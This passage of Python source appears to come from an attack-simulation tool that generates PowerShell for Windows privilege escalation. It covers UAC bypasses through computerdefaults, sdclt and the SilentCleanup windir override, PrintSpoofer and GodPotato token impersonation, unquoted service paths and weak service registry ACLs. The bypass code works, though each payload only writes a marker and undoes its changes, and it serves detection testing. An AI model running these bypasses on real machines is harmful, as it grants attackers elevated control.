# impersonation tools (PrintSpoofer / GodPotato) that report a caveat instead
# of failing when not in a service-context token, a read-only service-registry
# ACL scan, and a create-start-delete unquoted service-path test. Every registry
# change is restored immediately after launch and again in cleanup.
# ---------------------------------------------------------------------------

def _uac_computerdefaults_execute(params):
    tag = params["tag"]
    marker = _p(tag, "computerdefaults.marker")
    base = r"HKCU:\Software\Classes\ms-settings"
    cmd_key = base + r"\Shell\Open\command"
    cmdline = f"C:\\Windows\\System32\\cmd.exe /c echo computerdefaults-{tag} > {marker}"
    return (
        _h() +
        "$base = " + _q(base) + "\n"
        "$cmdKey = " + _q(cmd_key) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$cmdline = " + _q(cmdline) + "\n"
        "$tag = " + _q(tag) + "\n"
        "$r = [ordered]@{ technique = 'uac_computerdefaults'; key = $cmdKey; marker = $marker }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $marker) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "$pre = Test-Path $base\n"
        "$ours = $false\n"
        "if ($pre) {\n"
        "  try { if ((Get-ItemPropertyValue -Path $cmdKey -Name 'LogSimTag' -ErrorAction Stop) -eq $tag) "
        "{ $ours = $true } } catch {}\n"
        "}\n"
        "if ($pre -and -not $ours) {\n"
        "  $r.skipped_preexisting = $true\n"
        "  $r.exec_error = 'HKCU ms-settings key existed before the payload; not overwritten'\n"
        "} else {\n"
        "  try {\n"
        "    New-Item -Path $cmdKey -Force | Out-Null\n"
        "    Set-Item -Path $cmdKey -Value $cmdline\n"
        "    New-ItemProperty -Path $cmdKey -Name 'DelegateExecute' -Value '' "
        "-PropertyType String -Force | Out-Null\n"
        "    New-ItemProperty -Path $cmdKey -Name 'LogSimTag' -Value $tag "
        "-PropertyType String -Force | Out-Null\n"
        "    $r.key_written = $true\n"
        "  } catch { $r.key_written = $false; $r.exec_error = $_.Exception.Message }\n"
        "  if ($r.key_written) {\n"
        "    try {\n"
        "      Start-Process -FilePath 'computerdefaults.exe' -WindowStyle Hidden -ErrorAction Stop | Out-Null\n"
        "      $r.launched = $true\n"
        "    } catch { $r.launched = $false; $r.exec_error = $_.Exception.Message }\n"
        "    $deadline = (Get-Date).AddSeconds(8)\n"
        "    while (-not (Test-Path $marker) -and (Get-Date) -lt $deadline) "
        "{ Start-Sleep -Milliseconds 300 }\n"
        "    $r.marker_created = Test-Path $marker\n"
        "    Start-Sleep -Seconds 1\n"
        "    Remove-Item -Path $base -Recurse -Force -ErrorAction SilentlyContinue\n"
        "    $r.key_removed = -not (Test-Path $base)\n"
        "    if ($r.marker_created) { "
        "$r.result = 'computerdefaults auto-elevated the HKCU ms-settings command and wrote the marker' }\n"
        "    elseif ($r.launched) { "
        "$r.result = 'computerdefaults launched the ms-settings command (marker not seen yet)' }\n"
        "  }\n"
        "}\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _uac_computerdefaults_cleanup(params):
    tag = params["tag"]
    marker = _p(tag, "computerdefaults.marker")
    base = r"HKCU:\Software\Classes\ms-settings"
    cmd_key = base + r"\Shell\Open\command"
    cmdline = f"C:\\Windows\\System32\\cmd.exe /c echo computerdefaults-{tag} > {marker}"
    return (
        "$base = " + _q(base) + "\n"
        "$cmdKey = " + _q(cmd_key) + "\n"
        "$tag = " + _q(tag) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$cmdline = " + _q(cmdline) + "\n"
        "$ours = $false\n"
        "if (Test-Path $cmdKey) {\n"
        "  try { if ((Get-ItemPropertyValue -Path $cmdKey -Name 'LogSimTag' -ErrorAction Stop) -eq $tag) "
        "{ $ours = $true } } catch {}\n"
        "  if (-not $ours) { try { if ([string](Get-Item -Path $cmdKey).GetValue('') -eq $cmdline) "
        "{ $ours = $true } } catch {} }\n"
        "}\n"
        "if ($ours) { Remove-Item -Path $base -Recurse -Force -ErrorAction SilentlyContinue }\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "@{ removed = $true; key_present = (Test-Path $base) } | ConvertTo-Json -Compress\n"
    )


def _uac_sdclt_execute(params):
    tag = params["tag"]
    marker = _p(tag, "sdclt.marker")
    base = r"HKCU:\Software\Classes\Folder"
    cmd_key = base + r"\shell\open\command"
    cmdline = f"C:\\Windows\\System32\\cmd.exe /c echo sdclt-{tag} > {marker}"
    return (
        _h() +
        "$base = " + _q(base) + "\n"
        "$cmdKey = " + _q(cmd_key) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$cmdline = " + _q(cmdline) + "\n"
        "$tag = " + _q(tag) + "\n"
        "$r = [ordered]@{ technique = 'uac_sdclt'; key = $cmdKey; marker = $marker }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $marker) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "$pre = Test-Path $base\n"
        "$ours = $false\n"
        "if ($pre) {\n"
        "  try { if ((Get-ItemPropertyValue -Path $cmdKey -Name 'LogSimTag' -ErrorAction Stop) -eq $tag) "
        "{ $ours = $true } } catch {}\n"
        "}\n"
        "if ($pre -and -not $ours) {\n"
        "  $r.skipped_preexisting = $true\n"
        "  $r.exec_error = 'HKCU Folder class key existed before the payload; not overwritten'\n"
        "} else {\n"
        "  try {\n"
        "    New-Item -Path $cmdKey -Force | Out-Null\n"
        "    Set-Item -Path $cmdKey -Value $cmdline\n"
        "    New-ItemProperty -Path $cmdKey -Name 'DelegateExecute' -Value '' "
        "-PropertyType String -Force | Out-Null\n"
        "    New-ItemProperty -Path $cmdKey -Name 'LogSimTag' -Value $tag "
        "-PropertyType String -Force | Out-Null\n"
        "    $r.key_written = $true\n"
        "  } catch { $r.key_written = $false; $r.exec_error = $_.Exception.Message }\n"
        "  if ($r.key_written) {\n"
        "    try {\n"
        "      $p = Start-Process -FilePath 'sdclt.exe' -ArgumentList '/K' "
        "-PassThru -WindowStyle Hidden -ErrorAction Stop\n"
        "      $r.launched = $true\n"
        "    } catch { $r.launched = $false; $r.exec_error = $_.Exception.Message }\n"
        "    $deadline = (Get-Date).AddSeconds(8)\n"
        "    while (-not (Test-Path $marker) -and (Get-Date) -lt $deadline) "
        "{ Start-Sleep -Milliseconds 300 }\n"
        "    $r.marker_created = Test-Path $marker\n"
        "    if ($p -and -not $p.HasExited) { try { Stop-Process -Id $p.Id -Force -ErrorAction SilentlyContinue } catch {} }\n"
        "    Remove-Item -Path $base -Recurse -Force -ErrorAction SilentlyContinue\n"
        "    $r.key_removed = -not (Test-Path $base)\n"
        "    if ($r.marker_created) { $r.result = 'sdclt /K ran the HKCU Folder open command and wrote the marker' }\n"
        "    elseif ($r.launched) { $r.result = 'sdclt /K launched the HKCU Folder open command (marker not seen yet)' }\n"
        "  }\n"
        "}\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _uac_sdclt_cleanup(params):
    tag = params["tag"]
    marker = _p(tag, "sdclt.marker")
    base = r"HKCU:\Software\Classes\Folder"
    cmd_key = base + r"\shell\open\command"
    cmdline = f"C:\\Windows\\System32\\cmd.exe /c echo sdclt-{tag} > {marker}"
    return (
        "$base = " + _q(base) + "\n"
        "$cmdKey = " + _q(cmd_key) + "\n"
        "$tag = " + _q(tag) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$cmdline = " + _q(cmdline) + "\n"
        "$ours = $false\n"
        "if (Test-Path $cmdKey) {\n"
        "  try { if ((Get-ItemPropertyValue -Path $cmdKey -Name 'LogSimTag' -ErrorAction Stop) -eq $tag) "
        "{ $ours = $true } } catch {}\n"
        "  if (-not $ours) { try { if ([string](Get-Item -Path $cmdKey).GetValue('') -eq $cmdline) "
        "{ $ours = $true } } catch {} }\n"
        "}\n"
        "if ($ours) { Remove-Item -Path $base -Recurse -Force -ErrorAction SilentlyContinue }\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "@{ removed = $true; key_present = (Test-Path $base) } | ConvertTo-Json -Compress\n"
    )


def _uac_silentcleanup_execute(params):
    tag = params["tag"]
    marker = _p(tag, "silentcleanup.marker")
    state = _p(tag, "silentcleanup.state.json")
    task = r"\Microsoft\Windows\DiskCleanup\SilentCleanup"
    # windir expands into the task action %windir%\system32\cleanmgr.exe, so the
    # injected cmd /c writes the marker and `rem` comments out the remainder.
    windir_val = f"cmd.exe /c echo silentcleanup-{tag}>{marker} & rem"
    return (
        _h() +
        "$envKey = 'HKCU:\\Environment'\n"
        "$marker = " + _q(marker) + "\n"
        "$state = " + _q(state) + "\n"
        "$task = " + _q(task) + "\n"
        "$windirVal = " + _q(windir_val) + "\n"
        "$r = [ordered]@{ technique = 'uac_silentcleanup'; task = $task; marker = $marker }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $marker) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "if (-not (Test-Path $envKey)) { New-Item -Path $envKey -Force | Out-Null }\n"
        "$origExists = $false; $origValue = $null\n"
        "try {\n"
        "  $item = Get-Item -Path $envKey -ErrorAction Stop\n"
        "  $null = $item.GetValueKind('windir')\n"
        "  $origValue = [string]$item.GetValue('windir', $null, 'DoNotExpandEnvironmentNames')\n"
        "  $origExists = $true\n"
        "} catch { $origExists = $false; $origValue = $null }\n"
        "@{ existed = $origExists; value = $origValue } | ConvertTo-Json -Compress | "
        "Set-Content -Path $state -Encoding ASCII\n"
        "try {\n"
        "  New-ItemProperty -Path $envKey -Name 'windir' -Value $windirVal "
        "-PropertyType String -Force | Out-Null\n"
        "  $r.windir_set = $true\n"
        "  $r.original_existed = $origExists\n"
        "} catch { $r.windir_set = $false; $r.exec_error = $_.Exception.Message }\n"
        "if ($r.windir_set) {\n"
        "  try {\n"
        "    $p = Start-Process -FilePath 'schtasks.exe' -ArgumentList '/Run','/TN',$task "
        "-PassThru -WindowStyle Hidden -ErrorAction Stop\n"
        "    $r.launched = $true\n"
        "  } catch { $r.launched = $false; $r.exec_error = $_.Exception.Message }\n"
        "  $deadline = (Get-Date).AddSeconds(10)\n"
        "  while (-not (Test-Path $marker) -and (Get-Date) -lt $deadline) "
        "{ Start-Sleep -Milliseconds 400 }\n"
        "  $r.marker_created = Test-Path $marker\n"
        # Restore HKCU windir immediately (and again in cleanup if we crashed).
        "  try {\n"
        "    if ($origExists) { New-ItemProperty -Path $envKey -Name 'windir' "
        "-Value $origValue -PropertyType String -Force | Out-Null }\n"
        "    else { Remove-ItemProperty -Path $envKey -Name 'windir' -ErrorAction SilentlyContinue }\n"
        "    $r.windir_restored = $true\n"
        "  } catch { $r.windir_restored = $false }\n"
        "  if (Test-Path $state) { Remove-Item -Force $state -ErrorAction SilentlyContinue }\n"
        "  if ($r.marker_created) { $r.result = 'SilentCleanup ran the HKCU windir override and wrote the marker' }\n"
        "  elseif ($r.launched) { $r.result = 'SilentCleanup task launched (marker not seen yet)' }\n"
        "}\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _uac_silentcleanup_cleanup(params):
    marker = _p(params["tag"], "silentcleanup.marker")
    state = _p(params["tag"], "silentcleanup.state.json")
    return (
        "$envKey = 'HKCU:\\Environment'\n"
        "$marker = " + _q(marker) + "\n"
        "$state = " + _q(state) + "\n"
        "if (Test-Path $state) {\n"
        "  try {\n"
        "    $s = Get-Content -Path $state -Raw | ConvertFrom-Json\n"
        "    if ($s.existed) { New-ItemProperty -Path $envKey -Name 'windir' "
        "-Value ([string]$s.value) -PropertyType String -Force | Out-Null }\n"
        "    else { Remove-ItemProperty -Path $envKey -Name 'windir' -ErrorAction SilentlyContinue }\n"
        "  } catch {}\n"
        "  Remove-Item -Force $state -ErrorAction SilentlyContinue\n"
        "}\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "@{ removed = $true } | ConvertTo-Json -Compress\n"
    )


def _token_tool_execute(technique, tool_path, label, args_for):
    def execute(params):
        tag = params["tag"]
        marker = _p(tag, f"{technique}.marker")
        cmdline = f"cmd.exe /c echo {technique}-{tag}>{marker}"
        argline = args_for(cmdline)
        return (
            _h() +
            _tool_guard(tool_path) +
            "$marker = " + _q(marker) + "\n"
            "$r = [ordered]@{ technique = " + _q(technique) + "; exe = $exe; marker = $marker }\n"
            "New-Item -ItemType Directory -Force -Path (Split-Path $marker) | Out-Null\n"
            "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
            "try { $r.identity = (& whoami.exe 2>&1 | Out-String).Trim() } catch {}\n"
            "$r.service_context = [bool]($r.identity -match "
            "'nt authority\\\\(system|local service|network service)')\n"
            "try {\n"
            "  $p = Start-Process -FilePath $exe -ArgumentList " + _q(argline) +
            " -PassThru -WindowStyle Hidden -ErrorAction Stop\n"
            "  $r.launched = $true\n"
            "  try { Wait-Process -Id $p.Id -Timeout 20 -ErrorAction Stop } "
            "catch { if (-not $p.HasExited) { Stop-Process -Id $p.Id -Force -ErrorAction SilentlyContinue; "
            "$r.timed_out = $true } }\n"
            "  if ($p.HasExited) { try { $r.rc = $p.ExitCode } catch {} }\n"
            "} catch { $r.launched = $false; $r.exec_error = $_.Exception.Message }\n"
            "Start-Sleep -Seconds 2\n"
            "$r.marker_created = Test-Path $marker\n"
            "if ($r.marker_created) { $r.result = " + _q(label + " impersonated a privileged token and ran the marker child") + " }\n"
            "else { $r.result = " + _q(label + " ran but did not spawn the marker child "
                                       "(requires a service-context impersonation token)") + " }\n"
            "$r | ConvertTo-Json -Compress\n"
        )
    return execute


def _unquoted_service_path_execute(params):
    tag = params["tag"]
    svc = f"logsim-{tag}-unquoted"
    spaced = _p(tag, "unquoted dir")
    bat = spaced + "\\service.cmd"
    marker = _p(tag, "unquoted.marker")
    binpath = spaced + "\\service.exe"
    return (
        _h() +
        "$svc = " + _q(svc) + "\n"
        "$spaced = " + _q(spaced) + "\n"
        "$bat = " + _q(bat) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$binpath = " + _q(binpath) + "\n"
        "$r = [ordered]@{ technique = 'unquoted_service_path'; service = $svc; "
        "binpath = $binpath; binpath_quoted = $false }\n"
        "New-Item -ItemType Directory -Force -Path $spaced | Out-Null\n"
        "Set-Content -Path $bat -Value ('@echo off`r`necho unquoted-' + " + _q(tag) +
        " + '>' + $marker) -Encoding ASCII\n"
        # Read-only inventory of existing services whose ImagePath has spaces and
        # no surrounding quotes (real candidate list for T1574.009).
        "$cands = @()\n"
        "try {\n"
        "  $cands = @(Get-ChildItem 'HKLM:\\SYSTEM\\CurrentControlSet\\Services' -ErrorAction SilentlyContinue | "
        "ForEach-Object { $ip = $null; try { $ip = (Get-ItemProperty -Path $_.PSPath "
        "-Name 'ImagePath' -ErrorAction Stop).ImagePath } catch {}; "
        "if ($ip -and ($ip -notmatch '^\"') -and ($ip -match '\\s') -and "
        "($ip -notmatch '^\\\\SystemRoot|^\\\\??\\\\|^system32\\\\|^C:\\\\Windows\\\\System32\\\\')) "
        "{ $ip } }) | Select-Object -First 50\n"
        "} catch {}\n"
        "$r.candidate_count = @($cands).Count\n"
        "$r.candidates = @($cands | Select-Object -First 5)\n"
        "$r.created = $false; $r.deleted = $false; $r.create_rc = -1\n"
        # New-Service passes BinaryPathName straight to CreateService, so the
        # spaced path is stored unquoted (unlike an sc.exe quoted argument).
        "try {\n"
        "  New-Service -Name $svc -BinaryPathName $binpath -DisplayName $svc "
        "-StartupType Manual -ErrorAction Stop | Out-Null\n"
        "  $r.create_rc = 0; $r.created = $true\n"
        "} catch { $r.exec_error = $_.Exception.Message }\n"
        "if ($r.created) {\n"
        "  try {\n"
        "    $sp = Start-Process -FilePath 'sc.exe' -ArgumentList 'start',$svc "
        "-PassThru -WindowStyle Hidden -ErrorAction SilentlyContinue\n"
        "    if ($sp) { $null = $sp.WaitForExit(8000) }\n"
        "  } catch {}\n"
        "  & sc.exe stop $svc 2>&1 | Out-Null\n"
        "  & sc.exe delete $svc 2>&1 | Out-Null\n"
        "  Start-Sleep -Seconds 1\n"
        "  $r.deleted = ((& sc.exe query $svc 2>&1 | Out-String) -match 'FAILED 1060')\n"
        "}\n"
        "if ($r.created) { $r.result = 'created an unquoted service path (then deleted it)' }\n"
        "else { $r.result = ('unquoted service create blocked/failed (' + "
        "$r.exec_error + '); existing unquoted candidates=' + $r.candidate_count) }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _unquoted_service_path_cleanup(params):
    tag = params["tag"]
    svc = f"logsim-{tag}-unquoted"
    spaced = _p(tag, "unquoted dir")
    marker = _p(tag, "unquoted.marker")
    return (
        "& sc.exe stop " + _q(svc) + " 2>&1 | Out-Null\n"
        "& sc.exe delete " + _q(svc) + " 2>&1 | Out-Null\n"
        "foreach ($p in @(" + ",".join(_q(p) for p in (spaced, marker)) + ")) { "
        "if (Test-Path $p) { Remove-Item -Force -Recurse $p -ErrorAction SilentlyContinue } }\n"
        "@{ removed = $true } | ConvertTo-Json -Compress\n"
    )


def _service_registry_perms_execute(params):
    return (
        _h() +
        "$r = [ordered]@{ technique = 'service_registry_perms' }\n"
        "$root = 'HKLM:\\SYSTEM\\CurrentControlSet\\Services'\n"
        "$scanned = 0; $weak = @()\n"
        "try {\n"
        "  foreach ($k in (Get-ChildItem $root -ErrorAction SilentlyContinue)) {\n"
        "    $scanned++\n"
        "    try {\n"
        "      $acl = Get-Acl -Path $k.PSPath -ErrorAction Stop\n"
        "      foreach ($rule in $acl.Access) {\n"
        "        if ($rule.AccessControlType -ne 'Allow') { continue }\n"
        "        $id = [string]$rule.IdentityReference\n"
        "        if ($id -notmatch 'Everyone|BUILTIN\\\\Users|Authenticated Users|INTERACTIVE|LOCAL SERVICE|NETWORK SERVICE') { continue }\n"
        "        $rights = [string]$rule.RegistryRights\n"
        "        if ($rights -match 'SetValue|WriteKey|CreateSubKey|FullControl|ChangePermissions|TakeOwnership|Write') "
        "{ $weak += ($k.PSChildName + ' :: ' + $id + ' :: ' + $rights); break }\n"
        "      }\n"
        "    } catch {}\n"
        "  }\n"
        "  $r.executed = $true\n"
        "} catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "$r.scanned = $scanned\n"
        "$r.weak_count = @($weak).Count\n"
        "$r.weak_examples = @($weak | Select-Object -First 5)\n"
        "$r.result = ('scanned ' + $scanned + ' service registry keys; weak=' + $r.weak_count)\n"
        "$r | ConvertTo-Json -Compress\n"
    )


ACTIVITY_PAYLOADS.update({
    "uac_computerdefaults": {
        "description": "HKCU ms-settings command hijack launched via computerdefaults.exe "
                       "(auto-elevating binary); key and marker removed after launch and in "
                       "cleanup (T1548.002)",
        "execute": _uac_computerdefaults_execute,
        "cleanup": _uac_computerdefaults_cleanup,
        "judge": _judge("computerdefaults UAC bypass"), "needs": ("tag",)},
    "uac_sdclt": {
        "description": "HKCU Folder shell open command hijack launched via sdclt.exe /K "
                       "(auto-elevating binary); key and marker removed after launch and in "
                       "cleanup (T1548.002)",
        "execute": _uac_sdclt_execute, "cleanup": _uac_sdclt_cleanup,
        "judge": _judge("sdclt UAC bypass"), "needs": ("tag",)},
    "uac_silentcleanup": {
        "description": "HKCU Environment windir override with the DiskCleanup SilentCleanup "
                       "scheduled task; original windir saved to a state file and restored "
                       "immediately and in cleanup (T1548.002)",
        "execute": _uac_silentcleanup_execute,
        "cleanup": _uac_silentcleanup_cleanup,
        "judge": _judge("SilentCleanup UAC bypass"), "needs": ("tag",)},
    "printspoofer_token": {
        "description": "staged PrintSpoofer attempts token impersonation; reports a caveat "
                       "unless running in a service-context impersonation token (T1134.001)",
        "execute": _token_tool_execute(
            "printspoofer_token", PRINTSPOOFER, "PrintSpoofer",
            lambda cmd: f'-c "{cmd}"'),
        "cleanup": _rm_cleanup(lambda p: [_p(p["tag"], "printspoofer_token.marker")]),
        "judge": _tool_judge("PrintSpoofer token impersonation", "PrintSpoofer64.exe"),
        "needs": ("tag",)},
    "godpotato_token": {
        "description": "staged GodPotato attempts token impersonation; reports a caveat "
                       "unless running in a service-context impersonation token (T1068)",
        "execute": _token_tool_execute(
            "godpotato_token", GODPOTATO, "GodPotato",
            lambda cmd: f'-cmd "{cmd}"'),
        "cleanup": _rm_cleanup(lambda p: [_p(p["tag"], "godpotato_token.marker")]),
        "judge": _tool_judge("GodPotato token impersonation", "GodPotato-NET4.exe"),
        "needs": ("tag",)},
    "unquoted_service_path": {
        "description": "scan existing services for unquoted ImagePaths with spaces, then "
                       "create/start/delete a temporary unquoted service pointing at a "
                       "spaced scratch dir; artifacts and service removed in cleanup "
                       "(T1574.009)",
        "execute": _unquoted_service_path_execute,
        "cleanup": _unquoted_service_path_cleanup,
        "judge": _judge("unquoted service path"), "needs": ("tag",)},
    "service_registry_perms": {
        "description": "read-only scan of service registry key ACLs for non-privileged "
                       "write rights (T1574.011)",
        "execute": _service_registry_perms_execute, "cleanup": _noop_cleanup,
        "judge": _judge("service registry permission scan"), "needs": ()},
})
